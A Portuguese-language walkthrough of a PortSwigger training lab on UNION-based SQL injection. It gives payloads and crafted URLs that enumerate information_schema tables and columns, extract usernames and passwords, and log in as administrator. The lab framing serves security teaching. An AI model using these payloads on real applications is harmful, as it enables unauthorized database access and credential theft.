# Lab 09 — SQL injection attack, listing the database contents on non-Oracle databases

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle
**Categoria:** SQL Injection

## Objetivo
Listar o conteúdo do banco de dados para encontrar a tabela de usuários, descobrir as colunas de credenciais e fazer login como `administrator`.

## Vulnerabilidade
O parâmetro `category` é vulnerável a SQL injection em um banco PostgreSQL ou MySQL (não Oracle). O schema `information_schema` contém metadados sobre todas as tabelas e colunas do banco. A tabela de usuários tem um nome aleatório como `users_abcdef` — uma medida de ofuscação que não impede a enumeração, apenas exige o passo adicional de descoberta.

## Passos para resolver
1. Determinar número de colunas (são 2, ambas de texto):
   ```sql
   ' UNION SELECT NULL,NULL--
   ```

2. Listar todas as tabelas do banco:
   ```sql
   ' UNION SELECT table_name,NULL FROM information_schema.tables--
   ```
   URL: `/filter?category=Gifts'+UNION+SELECT+table_name,NULL+FROM+information_schema.tables--`
   Procure uma tabela com nome parecido com `users_xxxx`.

3. Listar colunas da tabela de usuários encontrada (substituir `'users_abcdef'` pelo nome real):
   ```sql
   ' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_abcdef'--
   ```
   URL: `/filter?category=Gifts'+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users_abcdef'--`
   A resposta exibirá as colunas, como `username_xxx` e `password_xxx`.

4. Extrair credenciais (substituindo pelos nomes reais de tabela e colunas):
   ```sql
   ' UNION SELECT username_xxx,password_xxx FROM users_abcdef--
   ```

5. Fazer login com as credenciais do `administrator` em `/login`.

**Dica de filtragem:** Para reduzir o ruído na listagem de tabelas, filtre por tabelas que não sejam do sistema:
```sql
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema='public'--
```

## Payload
Etapa 2 — listar tabelas:
```sql
' UNION SELECT table_name,NULL FROM information_schema.tables--
```

Etapa 3 — listar colunas:
```sql
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_abcdef'--
```

Etapa 4 — extrair credenciais:
```sql
' UNION SELECT username_xxx,password_xxx FROM users_abcdef--
```

## Por que funciona
- `information_schema` é um schema de metadados padrão em MySQL, PostgreSQL e Microsoft SQL Server.
- `information_schema.tables` lista todas as tabelas do banco com suas propriedades.
- `information_schema.columns` lista todas as colunas de todas as tabelas.
- O nome aleatório da tabela é uma medida de ofuscação que não impede a enumeração — a técnica de enumerar o schema revela o nome real da tabela independentemente.
